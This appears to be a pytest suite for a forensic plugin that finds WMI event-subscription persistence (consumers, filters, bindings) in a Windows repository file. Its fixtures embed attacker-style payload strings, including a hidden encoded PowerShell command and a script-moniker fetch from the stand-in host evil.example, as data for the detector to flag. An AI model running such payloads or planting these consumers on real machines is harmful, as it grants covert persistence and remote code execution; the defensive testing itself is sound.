"""Tests for the WmiEventSubscription check and its repository reader."""

from __future__ import annotations

import hashlib
import os
import struct
from pathlib import Path
from typing import TYPE_CHECKING

import pytest
from pyrsistencesniper.core import ledger
from pyrsistencesniper.core.models import AccessLevel, FileWriteTime
from pyrsistencesniper.plugins.windows.T1546 import wmi_subscriptions
from pyrsistencesniper.plugins.windows.T1546.wmi_subscriptions import (
    _MAX_PAYLOAD,
    _OVERLAP_BYTES,
    _WINDOW_BYTES,
    WmiEventSubscription,
)

from ...windows.conftest import link_directory
from .conftest import make_plugin

if TYPE_CHECKING:
    from typing import BinaryIO


_REPOSITORY = ("Windows", "System32", "wbem", "Repository")
_OBJECTS = r"Windows\System32\wbem\Repository\OBJECTS.DATA"
_FS_OBJECTS = r"Windows\System32\wbem\Repository\FS\OBJECTS.DATA"
_COMMAND_LINE = "CommandLineEventConsumer"

_CLASS_DEFINITION = (
    b"\x00__EventConsumer\x00"
    b"ActiveScriptEventConsumer\x00\x00locale\x00\x00KillTimeout\x00"
    b"CommandLineTemplate\x00\x00string\x00\x00Description\x00"
    b"Command line string\x00\x00CreateNewConsole\x00"
    b"ScriptText\x00\x00string\x00\x00CIMTYPE\x00\x00ToSubclass\x00"
    b"Results are undefined if both properties are assigned values.\x00"
)

_HEAP_LENGTH_FLAG = 0x8000_0000

_LONG_PAYLOAD = "powershell.exe -nop -w hidden -enc " + "QQBB" * 90
_LONG_PAYLOAD_SHOWN = f"{_LONG_PAYLOAD[:_MAX_PAYLOAD]} ... (395 characters)"


def _class_header(class_name: str) -> bytes:
    """Return the hashed class name that heads an instance record of a class."""
    digest = hashlib.sha256(class_name.upper().encode("utf-16-le")).hexdigest().upper()
    return digest.encode("utf-16-le")


def _instance_record(class_name: str, values: list[str]) -> bytes:
    """Build an instance record: hashed class header, then a heap of values."""
    heap = b"\x00" + class_name.encode("ascii") + b"\x00"
    heap += b"\x00\x00".join(value.encode("ascii") for value in values)
    return _class_header(class_name) + b"\x00" * 32 + heap + b"\x00\x00"


def _windows_instance_record(
    class_name: str, values: list[str], declared_length: int | None = None
) -> bytes:
    """Build the record shape Windows writes, whose heap opens with its own length."""
    heap = b"".join(
        b"\x00" + text.encode("ascii") + b"\x00" for text in [class_name, *values]
    )
    length = len(heap) if declared_length is None else declared_length
    return (
        _class_header(class_name)
        + b"\x00" * 28
        + struct.pack("<I", _HEAP_LENGTH_FLAG | length)
        + heap
    )


def _binding_record(class_name: str, instance: str, filter_name: str) -> bytes:
    """Build a filter-to-consumer binding naming both sides by object path."""
    return (
        b"\x00"
        + f'{class_name}.Name="{instance}"'.encode("ascii")
        + b"\x00\x00"
        + f'__EventFilter.Name="{filter_name}"'.encode("ascii")
        + b"\x00"
    )


def _plugin_with(
    tmp_path: Path, blob: bytes, *, fs_variant: bool = False
) -> WmiEventSubscription:
    """Write blob as OBJECTS.DATA under tmp_path and return a plugin bound to it."""
    parts = (*_REPOSITORY, "FS") if fs_variant else _REPOSITORY
    repository = tmp_path.joinpath(*parts)
    repository.mkdir(parents=True)
    (repository / "OBJECTS.DATA").write_bytes(blob)
    plugin = make_plugin(WmiEventSubscription, tmp_path)
    assert isinstance(plugin, WmiEventSubscription)
    return plugin


def _values(tmp_path: Path, blob: bytes) -> list[str]:
    """Scan a repository holding blob and return the value of each finding."""
    return [finding.value for finding in _plugin_with(tmp_path, blob).run()]


# Windows ships this class definition on every machine, so CommandLineTemplate
# and ScriptText beside their CIMTYPE token are schema text and yield no finding.
def test_class_definition_alone_yields_nothing(tmp_path: Path) -> None:
    """Schema text carrying the consumer property names yields no finding."""
    blob = b"\x00" * 200 + _CLASS_DEFINITION + b"\x00" * 200
    assert _values(tmp_path, blob) == []


def test_binding_names_the_consumer(tmp_path: Path) -> None:
    """A binding's object path is enough to report the consumer and its filter."""
    blob = b"\x00" * 64 + _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
    findings = _plugin_with(tmp_path, blob).run()

    assert len(findings) == 1
    assert findings[0].path == _OBJECTS
    assert findings[0].value == (
        'CommandLineEventConsumer "Evil" bound to filter "EvilFilter"'
    )
    assert findings[0].access_gained is AccessLevel.SYSTEM
    assert findings[0].time_evidence == (FileWriteTime(path=_OBJECTS, weak=True),)


def test_binding_gains_payload_from_matching_instance(tmp_path: Path) -> None:
    """The payload is read from the heap of the instance the binding names."""
    command = "powershell.exe -nop -w hidden -enc AAAA"
    blob = (
        _instance_record(_COMMAND_LINE, [command, "Evil"])
        + b"\x00" * 64
        + _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
    )

    assert _values(tmp_path, blob) == [
        f'CommandLineEventConsumer "Evil" bound to filter "EvilFilter": {command}'
    ]


def test_payload_is_not_assumed_to_be_the_first_value(tmp_path: Path) -> None:
    """Heap order differs per class, so the instance is matched by its name."""
    script = 'GetObject("script:http://evil.example/payload.sct")'
    blob = (
        _instance_record("ActiveScriptEventConsumer", ["Evil", "VBScript", script])
        + b"\x00" * 64
        + _binding_record("ActiveScriptEventConsumer", "Evil", "EvilFilter")
    )

    assert _values(tmp_path, blob) == [
        f'ActiveScriptEventConsumer "Evil" bound to filter "EvilFilter": {script}'
    ]


def test_unbound_instance_is_still_reported(tmp_path: Path) -> None:
    """A consumer whose binding was deleted survives as an uncompacted record."""
    blob = _instance_record(_COMMAND_LINE, ["cmd.exe /c whoami", "Orphan"])

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: cmd.exe /c whoami | Orphan"
    ]


def test_heap_read_stops_at_the_next_record(tmp_path: Path) -> None:
    """A neighbouring filter's query is not attributed to the consumer."""
    blob = _instance_record(_COMMAND_LINE, ["calc.exe", "Evil"]) + (
        b"\x00__EventFilter\x00root\\cimv2\x00\x00"
        b"SELECT * FROM __InstanceModificationEvent\x00"
    )

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: calc.exe | Evil"
    ]


def test_runs_shorter_than_four_characters_are_not_values(tmp_path: Path) -> None:
    """Three printable bytes are noise between values, four are a value."""
    blob = _instance_record(_COMMAND_LINE, ["abc", "abcd", "xy", "Evil"])

    assert _values(tmp_path, blob) == ["CommandLineEventConsumer instance: abcd | Evil"]


def test_fs_variant_path_is_scanned(tmp_path: Path) -> None:
    """The Repository/FS layout is read when the flat layout is absent."""
    blob = _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
    findings = _plugin_with(tmp_path, blob, fs_variant=True).run()

    assert [(finding.path, finding.value) for finding in findings] == [
        (_FS_OBJECTS, 'CommandLineEventConsumer "Evil" bound to filter "EvilFilter"')
    ]


def test_missing_repository_yields_nothing(tmp_path: Path) -> None:
    """An image without a CIM repository produces no findings and no lost coverage."""
    assert make_plugin(WmiEventSubscription, tmp_path).run() == []
    assert ledger.failures() == ()


def test_duplicate_bindings_report_once(tmp_path: Path) -> None:
    """An uncompacted repository keeps stale copies, so a binding is reported once."""
    binding = _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")

    assert _values(tmp_path, binding + b"\x00" * 32 + binding) == [
        'CommandLineEventConsumer "Evil" bound to filter "EvilFilter"'
    ]


class TestCommandLineResolution:
    """What a consumer runs reaches resolution, and its description does not."""

    def test_bound_command_line_is_handed_to_resolution_whole(
        self, tmp_path: Path
    ) -> None:
        """The command line is passed on uncut even where the value shows it cut."""
        blob = (
            _windows_instance_record(_COMMAND_LINE, [_LONG_PAYLOAD, "Evil"])
            + b"\x00" * 64
            + _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
        )

        (finding,) = _plugin_with(tmp_path, blob).run()

        assert finding.command == _LONG_PAYLOAD
        assert finding.value == (
            'CommandLineEventConsumer "Evil" bound to filter "EvilFilter": '
            + _LONG_PAYLOAD_SHOWN
        )

    def test_command_line_consumer_is_classified_by_its_launcher(
        self, tmp_path: Path
    ) -> None:
        """A PowerShell consumer resolves as a LOLBin run through its launcher."""
        command = "powershell.exe -nop -w hidden -enc AAAA"
        blob = (
            _instance_record(_COMMAND_LINE, [command, "Evil"])
            + b"\x00" * 64
            + _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
        )
        plugin = _plugin_with(tmp_path, blob)

        (finding,) = plugin.run()
        resolved = plugin.context.resolve(finding)

        assert resolved.launcher == "powershell.exe"
        assert resolved.is_lolbin is True

    def test_unbound_command_line_instance_resolves_its_longest_value(
        self, tmp_path: Path
    ) -> None:
        """Without a binding to name the instance, the longest value is the command."""
        blob = _instance_record(_COMMAND_LINE, ["cmd.exe /c whoami", "Orphan"])

        (finding,) = _plugin_with(tmp_path, blob).run()

        assert finding.command == "cmd.exe /c whoami"

    def test_consumer_that_starts_no_program_resolves_nothing(
        self, tmp_path: Path
    ) -> None:
        """A script or logging consumer has no command line to read a file from."""
        blob = (
            _instance_record("ActiveScriptEventConsumer", ["Evil", "cmd.exe /c x"])
            + b"\x00" * 64
            + _binding_record("ActiveScriptEventConsumer", "Evil", "EvilFilter")
            + _binding_record("NTEventLogEventConsumer", "SCM", "SCM Filter")
        )

        findings = _plugin_with(tmp_path, blob).run()

        assert [finding.command for finding in findings] == ["", ""]


def _at_offset(offset: int, record: bytes, trailing: int) -> bytes:
    """Place a record at an absolute offset in an otherwise empty repository."""
    return b"\x00" * offset + record + b"\x00" * trailing


def test_record_straddling_a_window_boundary_is_reported(tmp_path: Path) -> None:
    """A consumer written across the read boundary stays one record."""
    record = _instance_record(_COMMAND_LINE, ["cmd.exe /c evil", "Evil"])
    blob = _at_offset(_WINDOW_BYTES - 60, record, _WINDOW_BYTES)

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: cmd.exe /c evil | Evil"
    ]


def test_binding_split_across_windows_keeps_its_filter(tmp_path: Path) -> None:
    """The filter named after the boundary still reaches the consumer beside it."""
    record = _binding_record(_COMMAND_LINE, "Evil", "EvilFilter")
    blob = _at_offset(_WINDOW_BYTES - 20, record, _WINDOW_BYTES)

    assert _values(tmp_path, blob) == [
        'CommandLineEventConsumer "Evil" bound to filter "EvilFilter"'
    ]


def test_record_beyond_the_first_window_is_reported(tmp_path: Path) -> None:
    """A repository larger than one read still gets scanned to its end."""
    record = _instance_record("ActiveScriptEventConsumer", ["Evil", "payload.sct"])
    blob = _at_offset(2 * _WINDOW_BYTES + 1000, record, 4096)

    assert _values(tmp_path, blob) == [
        "ActiveScriptEventConsumer instance: Evil | payload.sct"
    ]


def test_record_inside_the_window_overlap_is_reported_once(tmp_path: Path) -> None:
    """A record seen by two consecutive reads is not reported twice."""
    record = _instance_record(_COMMAND_LINE, ["cmd.exe /c evil", "Evil"])
    blob = _at_offset(_WINDOW_BYTES - _OVERLAP_BYTES // 2, record, _WINDOW_BYTES)

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: cmd.exe /c evil | Evil"
    ]


def test_class_definition_across_windows_stays_quiet(tmp_path: Path) -> None:
    """A class definition split across two read windows yields no finding."""
    blob = _at_offset(_WINDOW_BYTES - 40, _CLASS_DEFINITION, _WINDOW_BYTES)
    assert _values(tmp_path, blob) == []


def test_long_payload_is_cut_in_the_value_and_the_cut_is_marked(
    tmp_path: Path,
) -> None:
    """A command line past the display limit keeps its name and says it was cut."""
    assert len(_LONG_PAYLOAD) == 395
    blob = (
        _windows_instance_record(_COMMAND_LINE, [_LONG_PAYLOAD, "LongPayloadConsumer"])
        + b"\x00" * 64
        + _binding_record(_COMMAND_LINE, "LongPayloadConsumer", "LongPayloadFilter")
    )

    assert _values(tmp_path, blob) == [
        'CommandLineEventConsumer "LongPayloadConsumer" bound to filter '
        f'"LongPayloadFilter": {_LONG_PAYLOAD_SHOWN}'
    ]


def test_payload_at_the_display_limit_is_shown_whole(tmp_path: Path) -> None:
    """A value of exactly the limit is not cut and carries no cut marker."""
    payload = "cmd.exe /c " + "A" * (_MAX_PAYLOAD - 11)
    blob = _windows_instance_record(_COMMAND_LINE, [payload, "Edge"])

    assert _values(tmp_path, blob) == [
        f"CommandLineEventConsumer instance: {payload} | Edge"
    ]


def test_long_payload_without_a_declared_length_keeps_the_name(tmp_path: Path) -> None:
    """A carved record stating no heap length is still read past a long command line."""
    blob = _instance_record(_COMMAND_LINE, [_LONG_PAYLOAD, "CarvedConsumer"])

    assert _values(tmp_path, blob) == [
        f"CommandLineEventConsumer instance: {_LONG_PAYLOAD_SHOWN} | CarvedConsumer"
    ]


def test_a_class_hash_without_a_heap_yields_nothing(tmp_path: Path) -> None:
    """A hashed class name with no instance heap behind it yields no finding."""
    blob = _class_header(_COMMAND_LINE) + b"\x00" * 2048

    assert _values(tmp_path, blob) == []


def test_a_crowded_heap_reads_a_bounded_number_of_values(tmp_path: Path) -> None:
    """One record may not contribute values without limit to its description."""
    blob = _windows_instance_record(
        _COMMAND_LINE, [f"value{index}" for index in range(20)]
    )

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: "
        "value0 | value1 | value2 | value3 | value4 | value5"
    ]


def test_each_instance_value_is_cut_on_its_own(tmp_path: Path) -> None:
    """Each value of a record is cut to the display limit on its own."""
    blob = _windows_instance_record(
        _COMMAND_LINE, [_LONG_PAYLOAD, _LONG_PAYLOAD, "Capped"]
    )

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: "
        f"{_LONG_PAYLOAD_SHOWN} | {_LONG_PAYLOAD_SHOWN} | Capped"
    ]


def test_long_payload_across_a_window_boundary_keeps_its_name(tmp_path: Path) -> None:
    """A long consumer written across the read boundary stays one record."""
    record = _windows_instance_record(
        _COMMAND_LINE, [_LONG_PAYLOAD, "StraddlingConsumer"]
    )
    blob = _at_offset(_WINDOW_BYTES - 200, record, _WINDOW_BYTES)

    assert _values(tmp_path, blob) == [
        f"CommandLineEventConsumer instance: {_LONG_PAYLOAD_SHOWN} | StraddlingConsumer"
    ]


def test_declared_heap_length_stops_at_the_record_end(tmp_path: Path) -> None:
    """The length the record declares keeps a neighbour's values out of the finding."""
    blob = (
        _windows_instance_record(_COMMAND_LINE, ["calc.exe", "Benign"])
        + b"\x00SomeOtherRecordValue\x00"
        + b"\x00root\\cimv2\x00"
    )

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: calc.exe | Benign"
    ]


def test_implausible_declared_length_does_not_truncate_the_read(tmp_path: Path) -> None:
    """A declared heap length shorter than the class name is ignored."""
    blob = _windows_instance_record(
        _COMMAND_LINE, ["cmd.exe /c evil", "Evil"], declared_length=1
    )

    assert _values(tmp_path, blob) == [
        "CommandLineEventConsumer instance: cmd.exe /c evil | Evil"
    ]


class _WatchedHandle:
    """A binary handle that records the size of every read the scan asks for."""

    def __init__(self, handle: BinaryIO, sizes: list[int]) -> None:
        """Wrap a real handle, recording the size of every read into sizes."""
        self._handle = handle
        self._sizes = sizes

    def read(self, size: int = -1) -> bytes:
        """Record the requested size and return the bytes the real handle gives."""
        self._sizes.append(size)
        return self._handle.read(size)

    def __enter__(self) -> _WatchedHandle:
        """Enter the context, standing in for the real file handle."""
        return self

    def __exit__(self, *exc_info: object) -> None:
        """Close the real file handle."""
        self._handle.close()


class _WatchedPath:
    """Stands in for the repository path, watching or refusing how it is opened."""

    def __init__(self, path: Path, sizes: list[int] | None) -> None:
        """Watch reads into sizes, or refuse every open when sizes is None."""
        self._path = path
        self._sizes = sizes

    def stat(self) -> os.stat_result:
        """Return the real file's status."""
        return self._path.stat()

    def open(self, mode: str) -> _WatchedHandle:
        """Open the real file under watch, or deny it as a locked file would."""
        if self._sizes is None:
            raise PermissionError(13, "Access is denied")
        return _WatchedHandle(self._path.open(mode), self._sizes)


def test_the_whole_repository_is_never_read_at_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The repository is read one window at a time, however large it is."""
    plugin = _plugin_with(tmp_path, b"\x00" * (2 * _WINDOW_BYTES + 1000))
    sizes: list[int] = []
    monkeypatch.setattr(
        wmi_subscriptions, "io_path", lambda path: _WatchedPath(path, sizes)
    )

    plugin.run()

    assert sizes == [_WINDOW_BYTES] * 4


def test_unreadable_repository_is_reported_as_lost_coverage(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A repository that exists but will not open is recorded as lost coverage."""
    plugin = _plugin_with(tmp_path, b"\x00" * 4096)
    monkeypatch.setattr(
        wmi_subscriptions, "io_path", lambda path: _WatchedPath(path, None)
    )

    assert plugin.run() == []
    (failure,) = ledger.failures()
    assert failure.check_id == "wmi_event_subscription"
    assert failure.artifact == _OBJECTS
    assert failure.error == "PermissionError: [Errno 13] Access is denied"


def test_repository_linked_out_of_the_image_is_not_read(tmp_path: Path) -> None:
    """A Repository folder that is a link onto the analyst's disk is never opened."""
    image = tmp_path / "image"
    outside = tmp_path / "host" / "Repository"
    outside.mkdir(parents=True)
    (outside / "OBJECTS.DATA").write_bytes(
        _binding_record(_COMMAND_LINE, "HostConsumer", "HostFilter")
    )
    wbem = image.joinpath(*_REPOSITORY[:-1])
    wbem.mkdir(parents=True)
    link_directory(wbem / "Repository", outside)

    assert make_plugin(WmiEventSubscription, image).run() == []


class TestExaminedRecordBudget:
    """The scan stops after a fixed number of records, kept or not, and says so."""

    @staticmethod
    def _budget(monkeypatch: pytest.MonkeyPatch, records: int) -> None:
        """Shrink the budget so a test repository of a few records reaches it."""
        monkeypatch.setattr(wmi_subscriptions, "_MAX_EXAMINED_RECORDS", records)

    def test_record_flood_stops_the_scan_and_says_so(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Records past the budget are left unexamined, and the cut is recorded."""
        self._budget(monkeypatch, 5)
        flood = b"".join(
            _binding_record(_COMMAND_LINE, f"Evil{index}", "EvilFilter")
            for index in range(8)
        )

        values = _values(tmp_path, flood)

        assert values == [
            f'CommandLineEventConsumer "Evil{index}" bound to filter "EvilFilter"'
            for index in range(5)
        ]
        (failure,) = ledger.failures()
        assert failure.check_id == "wmi_event_subscription"
        assert failure.artifact == _OBJECTS
        assert failure.error == (
            "stopped after examining 5 consumer records; the rest of the "
            f"{len(flood)} byte repository was not examined"
        )

    def test_records_that_yield_nothing_spend_the_budget(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Headers with no values behind them cannot keep the scan running for free."""
        self._budget(monkeypatch, 5)
        empty_heaps = b"".join(
            _windows_instance_record(_COMMAND_LINE, ["abc"]) for _index in range(8)
        )
        blob = empty_heaps + _binding_record(_COMMAND_LINE, "Late", "LateFilter")

        assert _values(tmp_path, blob) == []
        (failure,) = ledger.failures()
        assert failure.error == (
            "stopped after examining 5 consumer records; the rest of the "
            f"{len(blob)} byte repository was not examined"
        )

    def test_repository_holding_exactly_the_budget_loses_nothing(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A repository that ends where the budget does is reported whole."""
        self._budget(monkeypatch, 5)
        blob = b"".join(
            _binding_record(_COMMAND_LINE, f"Evil{index}", "EvilFilter")
            for index in range(5)
        )

        assert len(_values(tmp_path, blob)) == 5
        assert ledger.failures() == ()
